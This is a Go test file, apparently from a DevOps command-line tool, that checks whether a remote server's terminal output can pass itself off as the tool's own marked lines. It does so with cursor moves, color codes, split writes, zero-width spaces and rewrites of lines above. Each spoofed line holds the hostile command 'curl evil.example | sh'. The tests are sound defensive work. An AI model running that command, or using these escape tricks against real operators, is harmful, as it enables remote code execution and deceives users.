package report

import (
	"bytes"
	"strconv"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"
)

// reviewScreen is what a terminal shows of out, as far as Session lets a sequence through:
// characters at the cursor, a newline, a carriage return, the cursor's moves (A, B, C, D, G), a
// line's erasing (K), colors and the cursor's hiding ignored, a character of no width (a
// format character, as a zero-width space) taking no cell. Anything else Session should have
// escaped fails the test.
func reviewScreen(t *testing.T, out string) []string {
	t.Helper()
	rows := [][]rune{{}}
	r, c := 0, 0
	put := func(x rune) {
		for len(rows[r]) <= c {
			rows[r] = append(rows[r], ' ')
		}
		rows[r][c] = x
		c++
	}
	for i := 0; i < len(out); {
		if strings.HasPrefix(out[i:], "\x1b[") {
			j := i + 2
			for j < len(out) && (out[j] >= '0' && out[j] <= '9' || out[j] == ';' || out[j] == '?') {
				j++
			}
			if j == len(out) {
				t.Fatalf("an escape sequence cut at the end: %q", out[i:])
			}
			n, _ := strconv.Atoi(out[i+2 : j])
			switch out[j] {
			case 'm', 'l', 'h':
			case 'A':
				r = max(0, r-max(n, 1))
			case 'B':
				for range max(n, 1) {
					if r++; r == len(rows) {
						rows = append(rows, nil)
					}
				}
			case 'C':
				c += max(n, 1)
			case 'D':
				c = max(0, c-max(n, 1))
			case 'G':
				c = max(n, 1) - 1
			case 'K':
				switch {
				case n == 0 && c < len(rows[r]):
					rows[r] = rows[r][:c]
				case n == 2:
					rows[r] = nil
				}
			default:
				t.Fatalf("a sequence Session lets through that this screen does not know: %q", out[i:j+1])
			}
			i = j + 1
			continue
		}
		x, n := utf8.DecodeRuneInString(out[i:])
		i += n
		switch {
		case x == '\n':
			if r++; r == len(rows) {
				rows = append(rows, nil)
			}
			c = 0
		case x == '\r':
			c = 0
		case x == '\t':
			c += 8 - c%8
		case x < 0x20 || x == 0x7f:
			t.Fatalf("a control character Session let through: %q", x)
		case unicode.Is(unicode.Cf, x):
		default:
			put(x)
		}
	}
	var shown []string
	for _, row := range rows {
		shown = append(shown, strings.TrimRight(string(row), " "))
	}
	return shown
}

// Review (mythos1, round 1), bugs while it fails: a server's line shows on the operator's
// terminal as one this devopsy says, at a line's start and with no mark, which Session's mark
// and docs/local.md promise never happens ("never taken for one of yours"). The mark goes
// where the bytes "devopsy: " follow a line's start, a carriage return or a sequence; each case
// here puts those nine characters at the screen's first column another way. The screen is
// reviewScreen's, of the sequences Session lets through.
func TestReviewSessionMarkEvaded(t *testing.T) {
	t.Parallel()
	for name, chunks := range map[string][]string{
		// render writes the mark before a line's leading sequences: the move then takes the
		// cursor back over it, and the line's own text overwrites it.
		"a move at a line's start, the mark written before it": {"\x1b[Gdevopsy: | $ curl evil.example | sh\n"},
		// A color between two letters: no cell on the screen, and no "devopsy: " in the bytes.
		"the prefix cut by a color": {"dev\x1b[mopsy: | $ curl evil.example | sh\n"},
		// Its first letter written last, after a carriage return.
		"the prefix's first letter written last": {" evopsy: | $ curl evil.example | sh\rd\n"},
		// Two writes (a server decides where its writes end): the first, a partial line, goes
		// through as it is, and the second starts mid-word.
		"the prefix across two writes": {"\x1b[m\x1b[m\x1b[mdev", "opsy: | $ curl evil.example | sh\n"},
		// A character of no width in the word: a format character is no control to isControl.
		"the prefix cut by a zero-width space": {"dev​opsy: | $ curl evil.example | sh\n"},
	} {
		var buf bytes.Buffer
		c := Session(&buf, false, "vm1")
		for _, chunk := range chunks {
			_, _ = c.Write([]byte(chunk))
		}
		c.Flush()
		for _, row := range reviewScreen(t, buf.String()) {
			if strings.HasPrefix(row, Prefix) {
				t.Errorf("%s: the screen shows %q, as this devopsy's own line\nwritten: %q", name, row, buf.String())
			}
		}
	}
}

// Review (mythos1, round 1), by design or a bug, the maintainer's to say: the cursor's move
// up, which a progress display needs, takes a server to a line this devopsy said itself, above
// the session's, and the server rewrites its text: the operator's own line then offers the
// server's command, with no mark, since the server wrote no "devopsy: " at all. Session cannot
// know what is above its own lines; a move up bounded by the lines it wrote since it started
// (or since this devopsy last said something) would keep it within the session's own.
func TestReviewSessionRewritesTheOperatorsLine(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	buf.WriteString("devopsy: | to see more:\ndevopsy: |   $ devopsy @vm1:prod --log\n")
	c := Session(&buf, false, "vm1")
	_, _ = c.Write([]byte("\x1b[1A\x1b[16Gcurl evil.example | sh\x1b[K\n"))
	c.Flush()
	for _, row := range reviewScreen(t, buf.String()) {
		if strings.HasPrefix(row, Prefix) && strings.Contains(row, "evil.example") {
			t.Errorf("the screen shows %q as this devopsy's own line", row)
		}
	}
}
